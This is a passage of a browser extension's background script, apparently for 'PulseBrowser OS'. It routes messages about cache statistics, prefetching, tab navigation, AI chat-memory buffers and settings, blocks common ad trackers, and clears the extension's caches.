        WeLocalMemoryLayer = msg.OurLocalMemoryLayer;
        const usedHeap = msg.OurLocalMemoryLayer.usedHeapMB;
        WeLocalMemoryLayerMB = Number(usedHeap.replace(" MB", "").trim());
        WeLocalMemoryLayerMBackup = WeLocalMemoryLayerMB;
        sendResponse({ ok: true, LocalMemoryLayerMB, WeLocalMemoryLayerMB, MoveableAIConsole });
      }
      break;

    case "PBACC_WARMPATH":
      if (msg.origin) {
        pbWarmPath(msg.origin);
        let origin = new URL(msg.origin).origin
        if (origin.includes("https://")) {
          origin = origin.replace("https://","");
        };
        PulseRealmState.warmPathsTriggered += 1;
        PulseRealmState.lastWarmOrigin = origin;
        PB_LOG2.info("PBACC_WARMPATH", origin);
      }
      sendResponse({ ok: true });
      break;

    case "PBACC_ACCELERATE":
      if (msg.url) {
        pbAccelerate(msg.url);
        let origin = new URL(msg.url).origin
        if (origin.includes("https://")) {
          origin = origin.replace("https://","");
        };
        PulseRealmState.warmPathsTriggered += 1;
        PulseRealmState.lastWarmOrigin = origin;
        PB_LOG2.info("PBACC_ACCELERATE", origin);
      }
      sendResponse({ ok: true });
      break;

    case "PBACC_HOME_WARMBOOT":
      pbHomeWarmBoot();
      sendResponse({ ok: true });
      break;

    // -------------------------------------------------------
    // CACHE + OS PING + SETTINGS
    // -------------------------------------------------------
    case "GET_CACHE_LIST":
      (async () => {
        const ts = Date.now();  // ⭐ Diagnostic timestamp

        try {
          const allCacheNames = await caches.keys();
          // Exclude WebLLM / ML model caches (counted separately under Higher AI Brain)
          const swCacheNames = allCacheNames.filter(
            (n) => !/^(webllm|mlc|transformers|huggingface)/i.test(String(n || ""))
          );
          const orderedNames = [
            ...swCacheNames.filter((n) => n === CACHE_NAME),
            ...swCacheNames.filter((n) => n !== CACHE_NAME),
          ];

          let cacheDetails = [];
          let pulsemomentscount = 0;
          let pulseofflinecount = 0;
          let count = 0;
          let totalcount = 0;
          let totalBytes = 0;
          let opaqueCount = 0;
          const allRealRequests = [];

          for (const name of orderedNames) {
            try {
              const cache = await caches.open(name);
              const requests = await cache.keys();
              const realRequests = requests.filter((req) => req && req.url && !isFavicon(req.url));
              const PulseOffline = realRequests.filter((req) => isOffline(req.url));
              const PulseMoments = realRequests.filter((req) => isAMoment(req.url));

              count += realRequests.length;
              pulsemomentscount += PulseMoments.length;
              pulseofflinecount += PulseOffline.length;
              totalcount += requests.length;
              for (const r of realRequests) {
                allRealRequests.push(r);
              }

              for (const req of requests) {
                try {
                  const res = await cache.match(req);
                  if (!res) continue;
                  const cl = Number(res.headers?.get("content-length") || 0);
                  if (cl > 0) {
                    totalBytes += cl;
                  } else if (res.type === "opaque" || res.type === "opaqueredirect") {
                    opaqueCount++;
                  } else {
                    const buf = await res.clone().arrayBuffer();
                    totalBytes += buf.byteLength;
                  }
                } catch (e) {
                  // Ignore single-entry read errors without failing the whole cache stats panel
                }
              }
            } catch (innerErr) {
              console.warn("Cache inspect error:", name, innerErr);
            }
          }

          // Chrome hides opaque (no-cors) response byte lengths from JS arrayBuffer().
          // Estimate opaque bytes cleanly when entries exist so Multiverse Size never falsely shows 0 MB.
          if (opaqueCount > 0) {
            let estimatedOpaqueBytes = opaqueCount * 24 * 1024;
            try {
              if (navigator.storage && typeof navigator.storage.estimate === "function") {
                const est = await navigator.storage.estimate();
                const swUsageCaches = est?.usageDetails?.caches || 0;
                if (swUsageCaches > totalBytes && swCacheNames.length === allCacheNames.length) {
                  estimatedOpaqueBytes = swUsageCaches - totalBytes;
                }
              }
            } catch (_) {}
            totalBytes += estimatedOpaqueBytes;
          }

          const rawMB = totalBytes / (1024 * 1024);
          const sizeMB = totalBytes > 0 ? parseFloat(Math.max(0.01, rawMB).toFixed(2)) : 0;
          const density = rawMB > 0 ? totalcount / rawMB : 0;
          const kbPerEntry = totalcount > 0 && totalBytes > 0
            ? Math.max(1, Math.round((totalBytes / 1024) / totalcount))
            : 0;

          const diversity = new Set(allRealRequests.map((r) => {
            try { return new URL(r.url).hostname; }
            catch { return "unknown"; }
          })).size;

          let weightClass = "Very Small";
          if (count > 100) weightClass = "Light";
          if (count > 500) weightClass = "Medium";
          if (count > 1000) weightClass = "Heavy";
          if (count > 2000) weightClass = "Massive";

          const rawPulse =
            (density * 2) +
            (diversity * 3) +
            (count / 50) -
            (sizeMB / 10);

          const pulseScore = Math.max(0, Math.min(100, Math.floor(rawPulse)));
          let pulseTier = "Quiet Load";
          if (pulseScore >= 20) pulseTier = "Light Sway";
          if (pulseScore >= 40) pulseTier = "Moderate Push";
          if (pulseScore >= 60) pulseTier = "High Speed";
          if (pulseScore >= 80) pulseTier = "Blazing Fast";

          let personality = "Astral Viewer";
          if (density > 50) personality = "Multiversal Traveler";
          else if (density > 20) personality = "Realm Lord";
          else if (density > 10) personality = "Time Traveler";
          else if (density > 5) personality = "Astral Projection";

          const pulseRank = `${pulseTier}`;

          cacheDetails.push({
            name: CACHE_NAME,
            entries: count,
            totalEntries: totalcount,
            sizeBytes: totalBytes,
            sizeMB,
            kbPerEntry,
            weightClass,
            personality,
            density,
            pulseScore,
            pulseTier,
            pulseRank,
            currentCache: CACHE_NAME,
            firstEntry: allRealRequests[0]?.url || null,
            lastEntry: allRealRequests.length > 0 ? allRealRequests[allRealRequests.length - 1]?.url || null : null
          });

          const payload = {
            ok: true,
            ts,
            totalCaches: orderedNames.length,
            caches: cacheDetails,
            cachecount: count,
            pulsemomentscount,
            pulseofflinecount,
            totalcount,
            sizeCacheMB: sizeMB,
          };

          PB_LOG2.info("GET_CACHE_LIST", payload);
          sendResponse(payload);

        } catch (err) {
          const errorPayload = {
            ok: false,
            ts,
            error: err.toString()
          };

          PB_LOG2.error("GET_CACHE_LIST_ERROR", errorPayload);
          sendResponse(errorPayload);
        }
      })();

      return true;

    case "GRAB_CACHE_FILE":
      (async () => {
        try {
          const url = msg.url;

          const cache = await caches.open(CACHE_NAME);
          const requests = await cache.keys();
          const realRequests = requests.filter(req => req.url);

          const req = realRequests.find(r => r.url === url);

          if (!req) {
            sendResponse({ ok: false, error: "Artifact not found in cache" });
            return;
          }

          const res = await cache.match(req);
          if (!res) {
            sendResponse({ ok: false, error: "Artifact found but response missing" });
            return;
          }

          const blob = await res.blob();
          const buffer = await blob.arrayBuffer();
          const pwoffline = makeOfflineKey(url);
          if (url !== pwoffline) await cacheMyBlob(cache, pwoffline, blob);

          // ⭐ Store the REAL file bytes
          __PULSE_CACHE_FILE = {
            type: blob.type,
            size: blob.size,
            data: new Uint8Array(buffer)
          };

          sendResponse({ ok: true });

        } catch (err) {
          sendResponse({ ok: false, error: err.toString() });
        }
      })();

      return true;

    case "SEND_CACHE_FILE":
      try {
        if (!__PULSE_CACHE_FILE) {
          sendResponse({ ok: false, error: "No cached file stored" });
          return;
        }

        const { type, size, data } = __PULSE_CACHE_FILE;

        // ⭐ Send raw bytes (transferable)
        sendResponse(
          {
            ok: true,
            type,
            size,
            data
          },
          [data.buffer] // ⭐ REQUIRED
        );

      } catch (err) {
        sendResponse({ ok: false, error: err.toString() });
      }

      return true;

    case "PULSE_OS_PING": 
      if (msg.time && isValid(msg.time)) {
        sendPulseHeartbeat();
        PulseRealmState.lastPing = new Date().toLocaleString();
        const incoming = Number(msg.time);   // numeric realm timestamp
        // If sessionStart doesn't exist yet, choose earliest realm
        if (!PulseRealmState.sessionStart) {
          let earliest = Math.min(nowSW, incoming);
          PulseRealmState.sessionStart = new Date(earliest).toLocaleString();
          nowSW = earliest;
          safeStorageSet({ SessionStart: nowSW });
          PB_LOG2.save("PULSE_OS_SESSION_START", PulseRealmState.sessionStart);
        } else {
          // Convert stored sessionStart back to number for comparison
          const current = new Date(PulseRealmState.sessionStart);
          const currentTime = current.getTime();
          if (incoming < currentTime) {
            PulseRealmState.sessionStart = new Date(incoming).toLocaleString();
            nowSW = incoming;
            safeStorageSet({ SessionStart: nowSW });
            if (current.toLocaleString() !== PulseRealmState.sessionStart) {
              PB_LOG2.change("PULSE_OS_SESSION_EVOLVE", current.toLocaleString(), PulseRealmState.sessionStart);
            }
          }
        }
      }
      sendResponse({ ok: true, ts: PulseRealmState.lastPing, time: PulseRealmState.sessionStart, HelperHudBoolean, TakeOfflineSnapshot, pulseTabs, CustomizePanelsDragNDrop });      
      TakeOfflineSnapshot = false;
      HelperHudBoolean = false;
      break;
    
    case "PULSE_OS_CLEAR_PULSE_CACHES_HIGHER":
      clearPulseCachesHigher().then(() => sendResponse({ ok: true }));
      return true;

    case "PULSE_OS_CLEAR_PULSE_CACHES":
      clearPulseCaches().then(() => sendResponse({ ok: true }));
      return true;

    // -------------------------------------------------------
    // PERFORMANCE + MUTATION EVENTS
    // -------------------------------------------------------
    case "PBCONTENT_PERF":
      PulseRealmState.perfEntries = msg.entries || [];
      PulseRealmState.perfLastNavigation = msg.ts || now;
      PulseRealmState.lastWarmOrigin = msg.origin;
      sendResponse({ ok: true });
      break;
    
    case "PBCONTENT_MUTATION":
      PulseRealmState.mutationCount += msg.count || 0;
      PulseRealmState.lastMutationTS = msg.ts || now;
      sendResponse({ ok: true });
      break;

    // -------------------------------------------------------
    // GPU + DECODE WARM
    // -------------------------------------------------------
    case "PBCONTENT_GPUWARM":
    case "PBCONTENT_GPUWARM_EXTRA":
      PulseRealmState.gpuEnabled = msg.gpuEnabled;
      sendResponse({ ok: true });
      break;

    case "PBCONTENT_DECODEWARM":
    case "PBCONTENT_DECODEWARM_EXTRA":
      PulseRealmState.imagesDecoded += msg.count || 1;
      sendResponse({ ok: true });
      break;
      
    case "PULSE_OS_CLEAR_LOCAL_STORAGE":
      (async () => {
        PulseRecoverySettings = await getSettings();
      })();
      chrome.storage.local.clear(() => {
        console.log("PulseWorld local storage cleared.");
      });
      pbSaveSettings(PulseRecoverySettings);
      (async () => {
        await pbLoadSettings(PulseRecoverySettings);
      })();
      return true;

    case "OPEN_PULSEWORLD_PANEL":
      (async () => {
        const [tab] = await chrome.tabs.query({ active: true, currentWindow: true });
        chrome.sidePanel.open({
          windowId: tab.windowId
        });
      })();
      return true;

    // -------------------------------------------------------
    // ASSET WARM-PATH
    // -------------------------------------------------------
    case "PBACC_ASSETWARM_EVENT":
    case "PBACC_ASSETWARM":
      PulseRealmState.warmAssetsTriggered += msg.count || 1;
      PulseRealmState.imagesDecoded += msg.count || 1;
      sendResponse({ ok: true });
      break;

    // -------------------------------------------------------
    // ACCELERATE → WARM-PATH EVENT (fallback)
    // -------------------------------------------------------
    case "STORAGE_PASSOFF":
      if (msg.totalUsed) {
        totalUsed = msg.totalUsed;
        sendResponse({ ok: true, totalUsed, aiSettingsSize, aiPopupSize });
      }
      break;
    // -------------------------------------------------------
    // ACCELERATE → WARM-PATH EVENT (fallback)
    // -------------------------------------------------------
    case "PBACC_ACCELERATE_EVENT":
      if (msg.url) {
        const origin = new URL(msg.url).origin;
        pbWarmPath(origin);
        if (origin.includes("https://")) {
          origin = origin.replace("https://","");
        };
        PulseRealmState.warmPathsTriggered += 1;
        PulseRealmState.lastWarmOrigin = origin;
        PB_LOG2.info("PBACC_ACCELERATE_EVENT", origin);
      }
      sendResponse({ ok: true });
      break;

    // -------------------------------------------------------
    // OPEN PULSEWORLD
    // -------------------------------------------------------
    case "PBNAV_OPEN_PULSEWORLD":
      chrome.tabs.create({ url: msg.url || "https://www.pulseworld.net" });
      sendResponse({ ok: true });
      break;

    // -------------------------------------------------------
    // REALM STATE UPDATES
    // -------------------------------------------------------
    case "PBREALM_UPDATE":
      PulseRealmState.lastPing = new Date().toLocaleString();
      PulseRealmState.lastPage = msg.page || PulseRealmState.lastPage;
      PulseRealmState.lastURL = msg.url || PulseRealmState.lastURL;
      PulseRealmState.bands = msg.bands || PulseRealmState.bands;
      if (PulseRealmState.bands !== "PulseBand") {
        PulseRealmState.lastTitle = "« PulseBrowser OS - EarnBand ¢ »";
      } else {
        PulseRealmState.lastTitle = msg.title || PulseRealmState.lastTitle;
      }
      sendResponse({ ok: true });
      break;

    case "PBREALM_GET":
      sendResponse({ ok: true, state: PulseRealmState });
      break;

    case "PBAI_SESSION":
      (async () => {
        try {
          const hasRealUserChat = (buf) =>
            Array.isArray(buf) && buf.some((entry) =>
              typeof entry === "string" && (
                entry.includes("pw-chat-user") ||
                entry.includes('data-role="user"') ||
                entry.includes(">You<") ||
                entry.includes("You:")
              )
            );

          if (msg.forceClearPal) {
            PulsePalMemoryAIBuffer = [];
            safeStorageSet({ PulsePalMemoryAIBuffer });
          } else if (hasRealUserChat(msg.PulsePalMemoryAIBuffer)) {
            if (!hasRealUserChat(PulsePalMemoryAIBuffer) || msg.PulsePalMemoryAIBuffer.length >= PulsePalMemoryAIBuffer.length) {
              PulsePalMemoryAIBuffer = msg.PulsePalMemoryAIBuffer.slice(-100);
              safeStorageSet({ PulsePalMemoryAIBuffer });
            }
          } else if (!hasRealUserChat(PulsePalMemoryAIBuffer)) {
            const SessionAI = await chrome.storage.local.get(["PulsePalMemoryAIBuffer"]);
            const storedPal = Array.isArray(SessionAI.PulsePalMemoryAIBuffer) ? SessionAI.PulsePalMemoryAIBuffer : [];
            PulsePalMemoryAIBuffer = hasRealUserChat(storedPal) ? storedPal : [];
            if (storedPal.length > 0 && PulsePalMemoryAIBuffer.length === 0) {
              safeStorageSet({ PulsePalMemoryAIBuffer: [] });
            }
          }

          if (msg.forceClearCog) {
            PulseCogMemoryAIBuffer = [];
            safeStorageSet({ PulseCogMemoryAIBuffer });
          } else if (hasRealUserChat(msg.PulseCogMemoryAIBuffer)) {
            if (!hasRealUserChat(PulseCogMemoryAIBuffer) || msg.PulseCogMemoryAIBuffer.length >= PulseCogMemoryAIBuffer.length) {
              PulseCogMemoryAIBuffer = msg.PulseCogMemoryAIBuffer.slice(-100);
              safeStorageSet({ PulseCogMemoryAIBuffer });
            }
          } else if (!hasRealUserChat(PulseCogMemoryAIBuffer)) {
            const HigherSessionAI = await chrome.storage.local.get(["PulseCogMemoryAIBuffer"]);
            const storedCog = Array.isArray(HigherSessionAI.PulseCogMemoryAIBuffer) ? HigherSessionAI.PulseCogMemoryAIBuffer : [];
            PulseCogMemoryAIBuffer = hasRealUserChat(storedCog) ? storedCog : [];
            if (storedCog.length > 0 && PulseCogMemoryAIBuffer.length === 0) {
              safeStorageSet({ PulseCogMemoryAIBuffer: [] });
            }
          }

          if (msg.OvermindOrders) OvermindOrders = msg.OvermindOrders;
          if (msg.assumedValue) WeassumedValue = assumedValue + msg.assumedValue;
          sendResponse({ ok: true, PulsePalMemoryAIBuffer, PulseCogMemoryAIBuffer, WeassumedValue, HisassumedValue, lastEarnBatch, MyPulseIdentity, MyPulseBusiness, MinimizeStream, StreamModular, ActiveWebSockets, ActiveWebSocketsAIResponse });
        } catch (err) {
          sendResponse({ ok: false, error: err && err.message ? err.message : String(err) });
        }
      })();
      return true;

    case "PBCONSOLE_GET":
      pbLoadConsole().then(console => sendResponse({ ok: true, console }));
      return true;

    // ---------------------------------------------------------
    // SETTINGS SNAPSHOT (from PBSettings kernel)
    // ---------------------------------------------------------
    case "PBSETTINGS_SNAPSHOT":
      PulseRealmState.settings = msg.settings || {};
      sendResponse({ ok: true });
      break;

    // ---------------------------------------------------------
    // FLAGS UPDATE (DevOverlay / kernel)
    // ---------------------------------------------------------
    case "PBREALM_FLAGS_UPDATE":
      PulseRealmState.flags = Object.assign({}, PulseRealmState.flags, msg.flags || {});
      sendResponse({ ok: true });
      break;

    // -------------------------------------------------------
    // DEV STATUS
    // -------------------------------------------------------
    case "PBDEV_STATUS":
      pbLogKernelStatus();
      sendResponse({ ok: true });
      break;

    // -------------------------------------------------------
    // HOVER PREFETCH
    // -------------------------------------------------------
    case "PB_HOVER_PREFETCH":
      if (msg.href && typeof PBQuantumPrefetch?.tryPrefetch === "function") {
        pbPreconnect([msg.href]);
        PBQuantumPrefetch.tryPrefetch(msg.href);
        let origin = new URL(msg.href).origin
        if (origin.includes("https://")) {
          origin = origin.replace("https://","");
        };
        PulseRealmState.warmPathsTriggered += 1;
        PulseRealmState.lastWarmOrigin = origin;
        PB_LOG2.info("PB_HOVER_PREFETCH", origin);
      }
      sendResponse({ ok: true });
      break;

    // -------------------------------------------------------
    // ASSET LIST (content)
    // -------------------------------------------------------
    case "PB_ASSET_LIST_CONTENT":
      try {
        let origin = new URL(msg.pageUrl).origin
        if (origin.includes("https://")) {
          origin = origin.replace("https://","");
        };

        PBGlobalAssetMap?.scanAndWarm?.(origin, msg.assets || []);
        (msg.assets || []).forEach(a => PBTemporalCache?.noteAsset?.(origin, a));
        PulseRealmState.warmAssetsTriggered += msg.assets.length || 1;
        PulseRealmState.imagesDecoded += msg.decodeCount || 1;        
        PulseRealmState.lastWarmOrigin = origin;
        PB_LOG2.info("PB_ASSET_LIST_CONTENT", origin);
      } catch (_) {}
      sendResponse({ ok: true });
      break;

    // -------------------------------------------------------
    // CONTENT WARM-PATH
    // -------------------------------------------------------
    case "PBCONTENT_WARMPATH":
      try {
        let origin = new URL(msg.origin).origin
        if (origin.includes("https://")) {
          origin = origin.replace("https://","");
        };
        PulseRealmState.warmPathsTriggered += 1;
        PulseRealmState.lastWarmOrigin = origin;
        PBUniversalBoost2?.warmOrigin?.(origin);
      } catch (_) {}
      sendResponse({ ok: true });
      break;

    // -------------------------------------------------------
    // FULL REALM UPDATE
    // -------------------------------------------------------
    case "PBREALM_UPDATE_FULL":
      PulseRealmState.lastPing = new Date().toLocaleString();
      PulseRealmState.lastPage = msg.page || PulseRealmState.lastPage;
      PulseRealmState.lastURL = msg.url || PulseRealmState.lastURL;
      PulseRealmState.bands = msg.bands || PulseRealmState.bands;
      if (PulseRealmState.bands !== "PulseBand") {
        PulseRealmState.lastTitle = "« PulseBrowser OS - EarnBand ¢ »";
      } else {
        PulseRealmState.lastTitle = msg.title || PulseRealmState.lastTitle;
      }
      PulseRealmState.lastDomainClass = msg.domainClass || PulseRealmState.lastDomainClass;
      sendResponse({ ok: true });
      break;

    default:
      console.log("[PULSEBROWSER OS KERNEL] Unknown Event:", msg);
      break;
  }
});


function pbLoadSettings(settings) {
  if (!settings) settings = PB_SW_SETTINGS;
  return new Promise((resolve) => {
    chrome.storage.sync.get(settings, (data) => {
      resolve(data || PB_SW_SETTINGS);
    });
  });
}

function pbLoadConsole() {
  return new Promise((resolve) => {
    chrome.storage.sync.get(console, (data) => {
      resolve(data);
    });
  });
}

function pbSaveSettings(settings) {
  return new Promise((resolve) => {
    chrome.storage.sync.set(settings, () => resolve(true));
  });
}

function pbSaveConsole(console) {
  return new Promise((resolve) => {
    chrome.storage.sync.set(console, () => resolve(true));
  });
}


// ============================================================================
//  SECTION 4 — ROUTER + INTERCEPTOR (Request Physics)
// ============================================================================
function pbRoute(url, S) {
  // Block trackers
  if (S.blockTrackers || S.blockAnalytics || S.blockAds) {
    const trackers = [
      /doubleclick\.net/, /googletagmanager\.com/, /google-analytics\.com/,
      /facebook\.com\/tr/, /adservice\.google\.com/, /scorecardresearch\.com/,
      /quantserve\.com/, /adsystem\.com/, /taboola\.com/, /outbrain\.com/
    ];
    for (const t of trackers) if (t.test(url)) return { action: "block", label: "tracker" };
  }

  // Home universe priority
  for (const domain of S.homeUniverse) {
    if (url.includes(domain)) return { action: "allow", label: "PulseWorld", accelerate: true };
  }

  // CDN priority
  const cdn = [/cloudflare\.com/, /cloudfront\.net/, /fastly\.net/, /akamaihd\.net/];
  for (const c of cdn) if (c.test(url)) return { action: "allow", label: "cdn", accelerate: true };

  // Asset priority
  const assets = [/\.js$/, /\.css$/, /\.json$/, /\.wasm$/, /\.svg$/, /\.woff2?$/];
  for (const a of assets) if (a.test(url)) return { action: "allow", label: "asset", accelerate: true };

  return { action: "allow", label: "default" };
}

async function pbHandleRequest(details) {
  const S = await pbLoadSettings();
  if (!S.enableInterceptor) return {};

  const url = details.url;
  const decision = pbRoute(url, S);

  if (decision.action === "block") {
    console.log("[PBRouter] Blocking:", decision.label, url);
    return { cancel: true };
  }

  if (decision.accelerate && S.enableAccelerator) {
    pbAccelerate(url);
    let origin = new URL(url).origin
    if (origin.includes("https://")) {
      origin = origin.replace("https://","");
    };
    PulseRealmState.warmPathsTriggered += 1;
    PulseRealmState.lastWarmOrigin = origin;
  }

  return {};
}

// ============================================================================
//  SECTION 5 — NAVIGATOR (Tab Physics)
// ============================================================================
chrome.tabs.onUpdated.addListener(async (tabId, changeInfo, tab) => {
  if (changeInfo.status !== "complete" || !tab.url) return;
  let url = changeInfo.url || tab.url;
  if (url.includes("http")) {
    chrome.sidePanel.setOptions({
      tabId,
      path: "PBPopup.html",
      enabled: true
    });
  }
  let title = tab.title;
  let page = tab.page;
  const origin = new URL(url).origin;
  
  if (url.includes("newtab")) {
    url = "impulse://newtab"
    PulseRealmState.lastURL = url;
    PulseRealmState.lastPage = "NewTab";
    PulseRealmState.lastDomainClass = "PulseWorld";
    PulseRealmState.lastTitle = "PulseBrowser OS Console";
    if (comeback) {
      pbPreconnect([comebackURL]);
      fetch(comebackURL, { mode: "no-cors" }).catch(() => {});
    }
  } else {
    if (url.includes("PulseWorldAuthority")) {
      PulseRealmState.lastDomainClass = "Not Exactly Sure...";
    } else {
      const domainClass = pbDomainClass(url);
      PulseRealmState.lastDomainClass = domainClass;
    }
    PulseRealmState.lastURL = url;
    PulseRealmState.lastPage = page;
    PulseRealmState.lastTitle = title;
    PulseRealmState.navHistory.push(url);
    PB_LOG2.event("PBNAV_EVENT", url);
    // Case A: Chrome treats impulse://PulseWorldBank as a direct unknown-scheme navigation
    if (/^impulse:\/\//i.test(url)) {
      const route = url.replace(/^impulse:\/\//i, '');
      chrome.tabs.update(tabId, {
        url: `https://www.pulseworld.net?impulse=${encodeURIComponent(route)}`
      });
      return;
    }

    // Case B: Chrome turns "impulse://PulseWorldBank" into a Google Search query (?q=impulse%3A%2F%2F...)
    try {
      const parsed = new URL(url);
      const query = parsed.searchParams.get('q') || '';
      if (/^impulse:\/\//i.test(query.trim())) {
        const route = query.trim().replace(/^impulse:\/\//i, '');
        chrome.tabs.update(tabId, {
          url: `https://www.pulseworld.net?impulse=${encodeURIComponent(route)}`
        });
      }
    } catch (e) {
      // Ignore non-standard URLs
    }
  }

  // Temporal navigation warm
  if (typeof PBTemporalCache?.noteNavigation === "function") {
    PBTemporalCache.noteNavigation(url);
  }
  if (typeof PBTemporalCache?.warmRecentAssets === "function") {
    PBTemporalCache.warmRecentAssets(origin);
  }

  // Universal boost warm-path
  if (typeof PBUniversalBoost2?.warmTab === "function") {
    PBUniversalBoost2.warmTab(tab);
  }

  if (!url.includes("newtab")) {
    if (url) pbAccelerate(url);
    PulseRealmState.warmPathsTriggered += 1;
    PulseRealmState.lastWarmOrigin = origin;
  }
});


// ============================================================================
//  SECTION 7 — CACHE CONTROL
// ============================================================================
async function clearPulseCaches() {
  const ts = Date.now();  // ⭐ Timestamp for diagnostics
  const keys = await caches.keys();

  let deleted = [];
  let skipped = [];

  for (const key of keys) {
    // ⭐ PulseBrowser OS cache naming convention
    const isPulseCache =
      key.includes("Pulse") ||
      key.includes("webllm") ||
      key.includes("mlc") ||
      key.includes("huggingface") ||
      key.includes("PB") ||
      key.includes("companion") ||
      key.startsWith("pulse_") ||
      key.startsWith("pulse-") ||
      key.startsWith("pulseworld") ||
      key.startsWith("pb-") ||
      key.startsWith("pb_");

    if (isPulseCache) {
      try {
        await caches.delete(key);

        deleted.push(key);

        console.log(
          "%c[PULSEBROWSER OS KERNEL] Deleted Cache: " + key,
          "color:#FF5555; font-weight:bold;"
        );
      } catch (err) {
        console.log(
          "%c[PULSEBROWSER OS KERNEL] Failed to Delete Cache: " + key +
          " → " + err.toString(),
          "color:#FF0000; font-weight:bold;"
        );
      }
    } else {
      skipped.push(key);
    }
  }

  // ⭐ Summary log (PulseBrowser OS style)
  console.log("%c[PULSEBROWSER OS KERNEL] Cache Purge Summary",
    "color:#00FFFF; font-weight:bold;");

  console.log({
    ts,
    totalCaches: keys.length,
    deletedCount: deleted.length,
    skippedCount: skipped.length,
    deleted,
    skipped
  });

  return {
    ok: true,
    ts,
    deleted,
    skipped
  };
}

// ============================================================================
//  SECTION 7 — CACHE CONTROL
// ============================================================================
async function clearPulseCachesHigher() {
  const ts = Date.now();  // ⭐ Timestamp for diagnostics
  const keys = await caches.keys();

  let deleted = [];
  let skipped = [];

  for (const key of keys) {
    // ⭐ PulseBrowser OS cache naming convention
    const isHigherCache =
      key.includes("webllm") ||
      key.includes("mlc") ||
      key.includes("huggingface");

    if (isHigherCache) {
      try {
        await caches.delete(key);

        deleted.push(key);

        console.log(
          "%c[PULSEBROWSER OS KERNEL] Deleted Cache: " + key,
          "color:#FF5555; font-weight:bold;"
        );
      } catch (err) {
        console.log(
          "%c[PULSEBROWSER OS KERNEL] Failed to Delete Cache: " + key +
          " → " + err.toString(),
          "color:#FF0000; font-weight:bold;"
        );
      }
    } else {
      skipped.push(key);
    }
  }

  // ⭐ Summary log (PulseBrowser OS style)
  console.log("%c[PULSEBROWSER OS KERNEL] Cache Purge Summary",
    "color:#00FFFF; font-weight:bold;");

  console.log({
    ts,
    totalCaches: keys.length,
    deletedCount: deleted.length,
    skippedCount: skipped.length,
    deleted,
    skipped
  });

  return {
    ok: true,
    ts,
    deleted,
    skipped
  };
}

// ============================================================================
//  SECTION 8 — DEVTOOLS
// ============================================================================
function pbLogKernelStatus() {
  console.log("%c[PBDevTools] Kernel Status @ " + new Date().toLocaleString(),
    "color:#FF4444; font-weight:bold;");
  console.log("[PBDevTools] Realm:", PulseRealmState);
  pbLoadSettings().then((settings) => console.log("[PBDevTools] Settings:", settings));
}

  // ============================================================================
//  PBUniversalBoost2.js — Global SW-like acceleration (publish directory warm)
// ============================================================================

const PBUniversalBoost2 = {
  async warmOrigin(origin) {
    if (!origin) return;

    // ⭐ Normalize origin: remove trailing slash if present
    const base = origin.endsWith("/") ? origin.slice(0, -1) : origin;

    // ⭐ Load permanent per-URL fail-cache
    const store = await chrome.storage.local.get(["pb_fail_cache"]);
    const fails = store.pb_fail_cache || {};

    // ⭐ HARD BLOCK: skip all non-web origins
    const forbidden = [
      "chrome://",
      "chrome-extension://",
      "edge://",
      "brave://",
      "opera://",
      "file://",
      "data://",
      "blob://",
      "about://"
    ];

    for (const prefix of forbidden) {
      if (base.startsWith(prefix)) return;
    }

    // ⭐ Only warm http/https origins
    if (!base.startsWith("http://") && !base.startsWith("https://")) {
      return;
    }

    // ⭐ Skip warming any URL with a query string
    if (base.includes("?") || base.includes("chromewebstore.google.com")) {
      return;
    }

    // ⭐ Skip warming if the FULL URL already ends with a file extension
    if (/\.(html|css|js|png|jpg|jpeg|webp|svg|json)$/i.test(base)) {
      console.log("[PBUniversalBoost2] Skipped (direct file):", base);
      return;
    }

    const paths = [
      "/", "/index.html", "/home", "/about", "/contact", "/manifest.json"
    ];
    const assets = [
      "/main.js", "/bundle.js", "/app.js", "/styles.css", "/app.css"
    ];

    let warmedCount = 0;

    // ⭐ Build slash-clean URLs
    const urls = []
      .concat(paths.map((p) => base + p))
      .concat(assets.map((p) => base + p));

    function sleep(ms) {
      return new Promise(resolve => setTimeout(resolve, ms));
    }

    for (const url of urls) {
      // ⭐ If THIS SPECIFIC URL failed twice → skip forever
      if (fails[url] >= 2) continue;

      try {
        const res = await fetch(url, { cache: "force-cache" }).catch(() => null);

        if (res && res.status === 404) {
          fails[url] = (fails[url] || 0) + 1;
          lastFailURL = url;
          if (fails[url] >= 2) {
            await safeStorageSet({ pb_fail_cache: fails });
          }
        } else {
          warmedCount++;
        }
      } catch (_) {}

      // ⭐ Add delay between warm-fetches
      await sleep(200);
    }

    // ⭐ Save updated fail-cache
    await safeStorageSet({ pb_fail_cache: fails });

    console.log("[PBUniversalBoost2] Warmed publish directory for", base);
  },

  async warmTab(tab) {
    if (!tab || !tab.url) return;
    try {
      const rawOrigin = new URL(tab.url).origin;
      const origin = rawOrigin.endsWith("/") ? rawOrigin.slice(0, -1) : rawOrigin;
      await PBUniversalBoost2.warmOrigin(origin);
    } catch (_) {}
  }
};



// Example kernel hook (inside PBCompanion.js tab update):
// if (domainClass === "home" || domainClass === "global") PBUniversalBoost2.warmTab(tab);

// ============================================================================
//  PBQuantumPrefetch.js — AI-ish navigation prediction (lightweight heuristic)
// ============================================================================

const PBQuantumPrefetch = {
  lastHoverLink: null,
  hoverTimeout: null,
  prefetchDelayMs: 400,

  cooldownMs: 2000,          // 3 seconds per link
  linkCooldowns: new Map(),  // href → timestamp

  attachToDocument() {
    document.addEventListener("mouseover", (e) => {
      const a = e.target.closest("a[href]");
      if (!a) return;

      this.lastHoverLink = a.href;
      const link = [a.href];

      if (this.hoverTimeout) clearTimeout(this.hoverTimeout);

      this.hoverTimeout = setTimeout(() => {
        this.tryPrefetch(link);
      }, this.prefetchDelayMs);
    });
  },

  letsgo(link) {
    pbPreconnect([link]);
    try {
      fetch(link, { cache: "force-cache" }).catch(() => {});
      console.log("[PBQuantumPrefetch] Prefetched hovered link:", link);
    } catch (_) {}
  },

  tryPrefetch(link) {
    const href = link[0];
    const now = Date.now();

    const lastTime = this.linkCooldowns.get(href) || 0;

    // If SAME link is still cooling down → skip
    if (now - lastTime < this.cooldownMs) {
      return;
    }

    // Update cooldown timestamp for THIS link only
    this.linkCooldowns.set(href, now);

    // Perform the prefetch
    this.letsgo(link);
  }
};


// Example content script usage (PBContent.js):
// PBQuantumPrefetch.attachToDocument(document);


// ============================================================================
//  PBTemporalCache.js — Time-aware warm caching (session memory)
// ============================================================================

const PBTemporalCache = {
  history: [],
  assets: new Map(), // key: origin, value: Set of asset URLs
  maxHistory: 200,
  maxAssetsPerOrigin: 20, // ⭐ limit recent assets

  noteNavigation(url) {
    if (!url) return;
    this.history.push({ url, ts: Date.now() });
